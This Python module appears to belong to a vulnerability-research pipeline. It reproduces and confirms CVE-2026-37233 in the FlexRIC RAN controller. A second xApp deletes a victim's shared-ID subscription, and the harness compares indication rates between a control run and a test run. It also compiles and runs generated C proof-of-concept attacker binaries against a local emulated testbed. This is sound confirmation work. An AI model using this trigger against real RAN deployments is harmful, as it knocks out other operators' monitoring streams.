"""MINO runner: differential non-interference measurement on the live FlexRIC testbed.

Reproduces the CVE-2026-37233 confirmation via the NonInterferenceOracle. Two runs on
the same stack (nearRT-RIC + one emulated E2 node), both using only legitimate xApp
operations:

  * CONTROL: one long-lived KPM monitor xApp (the victim). Measures its steady
    indication count over the window.
  * TEST: the same victim, plus a short-lived second xApp that subscribes and then
    unsubscribes early. Measures the victim's indication count over the same window.

Both xApps are assigned RIC Request ID 1 (per-xApp, client-side), so the iApp map must
disambiguate them by xApp identity. If that ownership check is flawed (37233), the second
principal's delete removes the victim's subscription: the victim's observable stream
collapses while the RIC stays alive -- a cross-principal state change that FlexRIC's logs
cannot witness. The oracle confirms interference only from this differential (control
steady, test collapsed, RIC alive), reading the victim's real indication rate.

The victim xApp's run duration is read from the env var XAPP_DUR (a one-line, revertible
test instrumentation of examples/xApp/c/monitor/xapp_kpm_moni.c; backup at *.orig).

Usage (driver runs on Windows; the testbed is in WSL):
    python -m agent_pipeline.run_mino --victim-dur 35 --wsl-distro Ubuntu-22.04
"""

from __future__ import annotations

import argparse
import json
import re
import subprocess
from pathlib import Path

from agent_pipeline.confirmation.noninterference_oracle import NonInterferenceOracle
from agent_pipeline.confirmation.state_trace import StateTrace

DEFAULT_OUT = Path(__file__).resolve().parent.parent / "results" / "mino_result.json"


def _extract_ric_state(out: str) -> str:
    """Pull the RIC-side @@STATE@@ trace block emitted by the TEST phase."""
    m = re.search(r"RIC_STATE_BEGIN\n?(.*?)RIC_STATE_END", out, re.DOTALL)
    return m.group(1).strip() if m else ""

# Bash orchestration run inside WSL. {DUR} is the victim's run length; the second
# principal is short-lived. INDICATION markers are the victim's per-report prints.
_SCRIPT = r"""
F=/home/jacob/src/flexric
RIC=$F/build/examples/ric/nearRT-RIC
AG=$F/build/examples/emulator/agent/emu_agent_gnb
XAPP=$F/build/examples/xApp/c/monitor/xapp_kpm_moni
clean() {{ for p in nearRT-RIC emu_agent_gnb xapp_kpm_moni; do pkill -9 -x $p 2>/dev/null; done; sleep 1; }}

# ---- CONTROL: victim alone ----
clean
$RIC > /tmp/mino_ric_c.log 2>&1 & RP=$!
sleep 3; $AG > /tmp/mino_ag_c.log 2>&1 & AP=$!
sleep 4
XAPP_DUR={DUR} timeout $(({DUR}+20)) $XAPP > /tmp/mino_victim_c.log 2>&1 & VP=$!
wait $VP; kill -9 $AP $RP 2>/dev/null
echo "CONTROL_IND=$(grep -cE 'RRU.Prb|UE ID' /tmp/mino_victim_c.log)"

sleep 2
# ---- TEST: victim + short-lived second principal ----
clean
$RIC > /tmp/mino_ric_t.log 2>&1 & RP=$!
sleep 3; $AG > /tmp/mino_ag_t.log 2>&1 & AP=$!
sleep 4
XAPP_DUR={DUR} timeout $(({DUR}+20)) $XAPP > /tmp/mino_victim_t.log 2>&1 & VP=$!
sleep 2
XAPP_DUR=2 timeout 20 $XAPP > /tmp/mino_B.log 2>&1 & BP=$!
wait $BP
sleep 10
if kill -0 $RP 2>/dev/null; then echo "RIC_ALIVE=1"; else echo "RIC_ALIVE=0"; fi
wait $VP 2>/dev/null; kill -9 $AP $RP 2>/dev/null
echo "TEST_IND=$(grep -cE 'RRU.Prb|UE ID' /tmp/mino_victim_t.log)"
echo "VICTIM_ABORT=$(grep -cE 'Assertion|Aborted' /tmp/mino_victim_t.log)"
echo "WINDOW={DUR}"
echo "RIC_STATE_BEGIN"
grep '@@STATE' /tmp/mino_ric_t.log 2>/dev/null
echo "RIC_STATE_END"
"""


# Per-candidate differential: the VICTIM half (KPM monitor + rate counting) is the generic,
# reusable observability harness from docs/MINO_DESIGN.md §3; only the ATTACKER is candidate-specific
# (a compiled PoC binary that performs the predicted cross-principal operation), replacing the
# fixed 37233 "second KPM monitor". {ATTACKER} is a WSL path to that binary; it runs once,
# mid-window, after the victim's stream is established, then exits.
_SCRIPT_ATTACKER = r"""
F=/home/jacob/src/flexric
RIC=$F/build/examples/ric/nearRT-RIC
AG=$F/build/examples/emulator/agent/emu_agent_gnb
XAPP=$F/build/examples/xApp/c/monitor/xapp_kpm_moni
ATTACKER="{ATTACKER}"
clean() {{ for p in nearRT-RIC emu_agent_gnb xapp_kpm_moni $(basename "$ATTACKER"); do pkill -9 -x $p 2>/dev/null; done; sleep 1; }}

# ---- CONTROL: victim alone (attacker binary never runs) ----
clean
$RIC > /tmp/mino_ric_c.log 2>&1 & RP=$!
sleep 3; $AG > /tmp/mino_ag_c.log 2>&1 & AP=$!
sleep 4
XAPP_DUR={DUR} timeout $(({DUR}+20)) $XAPP > /tmp/mino_victim_c.log 2>&1 & VP=$!
wait $VP; kill -9 $AP $RP 2>/dev/null
echo "CONTROL_IND=$(grep -cE 'RRU.Prb|UE ID' /tmp/mino_victim_c.log)"

sleep 2
# ---- TEST: victim + the candidate's compiled attacker op ----
clean
$RIC > /tmp/mino_ric_t.log 2>&1 & RP=$!
sleep 3; $AG > /tmp/mino_ag_t.log 2>&1 & AP=$!
sleep 4
XAPP_DUR={DUR} timeout $(({DUR}+20)) $XAPP > /tmp/mino_victim_t.log 2>&1 & VP=$!
sleep {ATTACK_AT}
echo "ATTACK_START"
timeout 25 "$ATTACKER" > /tmp/mino_attacker.log 2>&1
echo "ATTACK_RC=$?"
sleep 10
if kill -0 $RP 2>/dev/null; then echo "RIC_ALIVE=1"; else echo "RIC_ALIVE=0"; fi
wait $VP 2>/dev/null; kill -9 $AP $RP 2>/dev/null
echo "TEST_IND=$(grep -cE 'RRU.Prb|UE ID' /tmp/mino_victim_t.log)"
echo "VICTIM_ABORT=$(grep -cE 'Assertion|Aborted' /tmp/mino_victim_t.log)"
echo "WINDOW={DUR}"
echo "RIC_STATE_BEGIN"
grep '@@STATE' /tmp/mino_ric_t.log 2>/dev/null
echo "RIC_STATE_END"
"""


def run_with_attacker(attacker_c_source: str, victim_dur: int, wsl_distro: str,
                      needs_asn: bool = True, poc_name: str = "mino_attacker",
                      attack_at: int | None = None) -> dict:
    """Per-candidate MINO: measure the victim's non-interference against a GENERATED attacker.

    ``attacker_c_source`` is a complete C PoC (e.g. from the scenario generator /
    ``_compile_e42_forged_id``) that performs the candidate's predicted cross-principal
    operation. It is compiled once, then run mid-window in the TEST phase against the live
    victim (KPM monitor). Returns the same verdict structure as ``run()`` — a confirmed
    37233-class flaw = the victim's indication stream collapses in TEST vs CONTROL while the
    RIC stays alive. No fixed 37233 harness; the attack comes from the candidate's scenario.
    """
    from agent_pipeline.testbed.runner import TestbedRunner

    runner = TestbedRunner()
    ok, bin_path, err = runner.compile_poc(attacker_c_source, poc_name, needs_asn=needs_asn)
    if not ok or not bin_path:
        return {"cve": "authorization", "compile_ok": False,
                "compile_error": (err or "")[:1200],
                "verdict": {"confirmed": False, "reasoning": "attacker PoC did not compile"}}

    at = attack_at if attack_at is not None else max(4, victim_dur // 3)
    script = _SCRIPT_ATTACKER.format(ATTACKER=bin_path, DUR=victim_dur, ATTACK_AT=at)
    pre = _bash_prefix(wsl_distro)
    subprocess.run(
        pre + ["bash", "-c", "cat > /tmp/mino_atk_run.sh && sed -i 's/\\r$//' /tmp/mino_atk_run.sh"],
        input=script, text=True, encoding="utf-8", errors="replace", timeout=30,
    )
    proc = subprocess.run(
        pre + ["bash", "/tmp/mino_atk_run.sh"],
        capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=400,
    )
    out = proc.stdout or ""

    def _int(key: str, default: int = 0) -> int:
        m = re.search(rf"{key}=(\d+)", out)
        return int(m.group(1)) if m else default

    control_ind = _int("CONTROL_IND")
    test_ind = _int("TEST_IND")
    ric_alive = _int("RIC_ALIVE") == 1
    victim_abort = _int("VICTIM_ABORT") > 0
    window = _int("WINDOW", victim_dur)
    attack_ran = "ATTACK_START" in out

    ric_state = _extract_ric_state(out)
    victim_xapp = StateTrace.parse(ric_state).victim_xapp() if ric_state else None

    oracle = NonInterferenceOracle()
    verdict = oracle.judge(
        control_indications=control_ind, control_window_s=window,
        attack_indications=test_ind, attack_window_s=window, ric_alive=ric_alive,
        ric_log=ric_state, victim_xapp_id=victim_xapp,
    )
    return {
        "cve": "authorization (per-candidate)",
        "compile_ok": True,
        "attacker_ran": attack_ran,
        "control_indications": control_ind,
        "test_indications": test_ind,
        "window_s": window,
        "ric_alive": ric_alive,
        "victim_xapp_aborted": victim_abort,
        "verdict": {
            "confirmed": verdict.confirmed,
            "victim_rate_control": verdict.victim_rate_control,
            "victim_rate_attack": verdict.victim_rate_attack,
            "drop_ratio": verdict.drop_ratio,
            "reasoning": verdict.reasoning,
            "distance_to_threshold": verdict.distance_to_threshold,
            "ric_side_victim_indications": verdict.ric_side_victim_indications,
            "ownership_violations": verdict.ownership_violations,
        },
        "note": (
            "Per-candidate differential non-interference: the attacker is the candidate's "
            "OWN generated cross-principal PoC (not the fixed 37233 second-xApp). Confirmed by "
            "the victim's observed indication-rate collapse with the RIC alive."
        ),
        "_raw": out,
    }


def _in_wsl() -> bool:
    """True when this process is already inside a WSL/Linux shell (so there is no `wsl`
    command to call and we should run bash directly)."""
    import shutil
    try:
        if "microsoft" in open("/proc/version").read().lower():
            return True
    except Exception:
        pass
    return shutil.which("wsl") is None


def _bash_prefix(wsl_distro: str) -> list[str]:
    """Command prefix to reach a bash shell on the testbed: direct when already inside
    WSL, via `wsl -d <distro>` when driving from Windows."""
    return [] if _in_wsl() else ["wsl", "-d", wsl_distro, "--"]


def run(victim_dur: int, wsl_distro: str) -> dict:
    script = _SCRIPT.format(DUR=victim_dur)
    # Write the script to a file and execute it. Backgrounding (& / wait) is unreliable
    # when bash reads the script from piped stdin (-s), so we run a real file instead
    # (same approach as testbed/runner.py). Works both from Windows (via `wsl`) and from
    # inside WSL (direct bash) -- see _bash_prefix.
    pre = _bash_prefix(wsl_distro)
    subprocess.run(
        pre + ["bash", "-c", "cat > /tmp/mino_run.sh && sed -i 's/\\r$//' /tmp/mino_run.sh"],
        input=script, text=True, encoding="utf-8", errors="replace", timeout=30,
    )
    proc = subprocess.run(
        pre + ["bash", "/tmp/mino_run.sh"],
        capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=400,
    )
    out = proc.stdout

    def _int(key: str, default: int = 0) -> int:
        m = re.search(rf"{key}=(\d+)", out)
        return int(m.group(1)) if m else default

    control_ind = _int("CONTROL_IND")
    test_ind = _int("TEST_IND")
    ric_alive = _int("RIC_ALIVE") == 1
    victim_abort = _int("VICTIM_ABORT") > 0
    window = _int("WINDOW", victim_dur)

    ric_state = _extract_ric_state(out)
    victim_xapp = StateTrace.parse(ric_state).victim_xapp() if ric_state else None

    oracle = NonInterferenceOracle()
    verdict = oracle.judge(
        control_indications=control_ind, control_window_s=window,
        attack_indications=test_ind, attack_window_s=window, ric_alive=ric_alive,
        ric_log=ric_state, victim_xapp_id=victim_xapp,
    )
    return {
        "cve": "CVE-2026-37233",
        "control_indications": control_ind,
        "test_indications": test_ind,
        "window_s": window,
        "ric_alive": ric_alive,
        "victim_xapp_aborted": victim_abort,
        "verdict": {
            "confirmed": verdict.confirmed,
            "victim_rate_control": verdict.victim_rate_control,
            "victim_rate_attack": verdict.victim_rate_attack,
            "drop_ratio": verdict.drop_ratio,
            "reasoning": verdict.reasoning,
            "distance_to_threshold": verdict.distance_to_threshold,
            "ric_side_victim_indications": verdict.ric_side_victim_indications,
            "ownership_violations": verdict.ownership_violations,
        },
        "note": (
            "Differential non-interference confirmation. Both xApps use legitimate "
            "operations; the second principal's unsubscribe removes the victim's "
            "subscription (shared RIC Request ID 1, flawed ownership check). Confirmed by "
            "the victim's observed indication-rate collapse with the RIC alive -- a "
            "state change FlexRIC's logs cannot witness. victim_xapp_aborted is a "
            "secondary client-side availability impact."
        ),
        "_raw": out,
    }


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--victim-dur", type=int, default=35)
    ap.add_argument("--wsl-distro", default="Ubuntu-22.04")
    ap.add_argument("--out", default=str(DEFAULT_OUT))
    args = ap.parse_args()

    result = run(args.victim_dur, args.wsl_distro)
    out = Path(args.out)
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_text(json.dumps(result, indent=2), encoding="utf-8")

    v = result["verdict"]
    print("=" * 60)
    print(f"MINO / CVE-2026-37233 confirmation")
    print(f"  control: {result['control_indications']} ind | test: {result['test_indications']} ind "
          f"| window: {result['window_s']}s | RIC alive: {result['ric_alive']}")
    print(f"  victim rate {v['victim_rate_control']} -> {v['victim_rate_attack']} ind/s "
          f"({v['drop_ratio']*100:.0f}% drop)")
    print(f"  CONFIRMED: {v['confirmed']}")
    print(f"  (victim xApp also aborted: {result['victim_xapp_aborted']})")
    print(f"  -> {out}")


if __name__ == "__main__":
    main()
